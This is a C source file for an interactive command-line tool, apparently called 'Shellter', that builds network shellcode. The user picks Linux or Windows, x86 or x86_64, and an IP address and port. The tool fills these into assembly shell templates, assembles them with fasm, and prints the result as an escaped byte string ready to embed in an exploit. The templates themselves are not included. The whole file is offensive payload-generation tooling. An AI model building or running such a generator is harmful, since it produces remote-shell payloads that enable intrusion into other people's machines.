#include "shellter.h"


static const char *PLATFORMS[PLATFORMS_COUNT] = {"Linux", "Windows"};
static const char *ARCHS[ARCH_COUNT] = {"x86", "x86_64"};


typedef void (*func)(Shell *shell);
static const func MENU_OPTIONS[MENU_OPTIONS_COUNT] = {getPlatform, getArch, getIP, getPort, build, quit};



void startShellter() {
  Shell shell = initShell();
  memcpy(shell.ip, "192.168.1.0", 12);


  while (1) {
      menu(&shell);

      int option = getOption();
      if (option >= 0 && option < MENU_OPTIONS_COUNT)
          MENU_OPTIONS[option](&shell);
  } 
}




static Shell initShell() {
  Shell shell;
  shell.arch = 0;
  shell.platform = 0;
  shell.port = 6969;

      
  return shell;
}


static void logo() {
  system(CLEAR);
  printf("\t\t  _________.__           .__  .__   __\n"); 
  printf("\t\t /   _____/|  |__   ____ |  | |  |_/  |_  ___________\n");
  printf("\t\t \\_____  \\ |  |  \\_/ __ \\|  | |  |\\   __\\/ __ \\_  __ \\\n");
  printf("\t\t /        \\|   Y  \\  ___/|  |_|  |_|  | \\  ___/|  | \\/\n");
  printf("\t\t/_______  /|___|  /\\___  >____/____/__|  \\___  >__|\n");
  printf("\t\t        \\/      \\/     \\/                    \\/\n");
}

static void menu(const Shell *SHELL) {
  logo();

  printf("[0] - Platform: %7s\t\t\t[1] - Arch: %s\n", PLATFORMS[SHELL->platform], ARCHS[SHELL->arch]);
  printf("[2] - IP: %15s\t\t[3] - Port: %d\n", SHELL->ip, SHELL->port);
  printf("[4] - Build\t\t\t\t[5] - Exit\n");
  printf(">>> ");
}






static void getPlatform(Shell *shell) {
  int temp = customOptions("Platform", PLATFORMS, PLATFORMS_COUNT);
  shell->platform = temp == -1 ? shell->platform : temp;
}

static void getArch(Shell *shell) {
  int temp = customOptions("Arch", ARCHS, ARCH_COUNT);
  shell->arch = temp == -1 ? shell->arch : temp;
}

static void getIP(Shell *shell) {
  char temp[16];
  memcpy(temp, shell->ip, 16);

  getchar();
  while (1) {
    logo();
    printf("Enter ip: ");


    if (getLine(temp, 16) == 1) {
        return;
    }
    else if (inet_addr(temp) == -1) {
        printf("Invalid ip. Press any key\n");
        getchar();

        continue;
    }


    memcpy(shell->ip, temp, 16);
    break;
  }
}

static void getPort(Shell *shell) {
  int temp;

  while (1) {
    logo();
    printf("Enter port(current %d): ", shell->port);
    temp = getOption();
    if (temp >= 1 && temp <= 65535) {
      shell->port = temp;
      break;
    }
  }
}

static void build(Shell *shell) {
  logo();
  
  char path[30];
  snprintf(path, 30, "shells/%s/%s/main.asm", PLATFORMS[shell->platform], ARCHS[shell->arch]);
  printf("SHELL: %s\n", path);

  FILE *file = fopen(path, "r");
  if (file == NULL) {
    printf("Cant find any shell with this params...\n");
    getchar();
    getchar();

    return;
  }

  
  fseek(file, 0, SEEK_END);
  int file_size = ftell(file);
  fseek(file, 0, SEEK_SET);
  
  char *buffer = malloc(sizeof(char) * (file_size+SAFETY_ZONE));
  char *format = malloc(sizeof(char) * (file_size+1));
  if (buffer == NULL || format == NULL) {
    printf("ERROR: Cant allocate mem for payload buffer\n");
    getchar();
    getchar();

    free(buffer);
    free(format);
    fclose(file);
    return;
  }

  fread(format, 1, file_size, file);
  fclose(file);


  int nwrite = snprintf(buffer, file_size+SAFETY_ZONE, format, inet_addr(shell->ip), htons(shell->port));
  free(format);

  file = fopen("tmp/main.asm", "w+");
  if (file == NULL) {
    printf("ERROR: Cant create temp file\n");
    getchar();
    getchar();

    free(buffer);
    fclose(file);
    return;
  }

  fwrite(buffer, 1, nwrite, file);
  fclose(file);
  free(buffer);


  system("fasm tmp/main.asm");
  system("objdump -d tmp/main.o |grep '[0-9a-f]:'|grep -v 'file'|cut -f2 -d:|cut -f1-7 -d' '|tr -s ' '|tr '\t' ' '|sed 's/ $//g'|sed 's/ /\\\\x/g'|paste -d '' -s |sed 's/^/\"/'|sed 's/$/\"/g'");
  getchar();
  getchar();
}

static void quit(Shell *shell) {
  logo();
  exit(0);
}



static int customOptions(const char *OPTIONS_TITTLE, const char *OPTIONS[], int options_count) {
  while (1) {
    printValidOptions(OPTIONS_TITTLE, OPTIONS, options_count);

    int option = getOption();
    if (option == 0)
      return -1;
    else if (option >= 1 && option <= options_count)
      return option-1;
  }   
}


static void printValidOptions(const char *OPTIONS_TITTLE, const char *OPTIONS[], int options_count) {
  logo();
  
  printf("\t\t   %s\n", OPTIONS_TITTLE);
  for (int i = 1; i < options_count+1; i++) 
    printf("[%d] - %s\n", i, OPTIONS[i-1]);
      
  printf("[0] - Back\n");
  printf(">>> ");
}



static int getOption() {
  int option;
  if (!scanf("%d", &option)) {
    skipInput();
    return -1;
  }

  return option;
}



static int getLine(char *buffer, int max) {
  int symb;
  int symbols_count = 0;

  while (symbols_count < max-1 && (symb = getchar()) != EOF && symb != '\n') 
    buffer[symbols_count++] = symb;
  buffer[symbols_count++] = '\0';
  if (symbols_count >= max) 
    skipInput();


  return symbols_count;
}



static void skipInput() {
  int symb;
  while ((symb = getchar()) != EOF && symb != '\n');
}

